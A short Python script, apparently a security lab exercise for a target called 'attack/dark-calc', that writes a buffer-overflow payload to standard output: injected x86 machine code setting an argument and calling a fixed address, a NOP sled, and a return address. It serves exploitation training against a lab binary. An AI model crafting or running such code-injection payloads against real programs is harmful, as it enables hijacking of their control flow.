#!/usr/bin/env python3
"""Task 2: build the payload for attack/dark-calc.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys

payload = b"\xBF\x04\x00\x00\x00\xB8\x87\x1A\x40\x00\xFF\xD0"
payload += b"\x90" * 12
payload += b"\xd0\x0f\x80\x00\x10\x72\x00\x00"
payload +=  b"\n"
sys.stdout.buffer.write(payload)
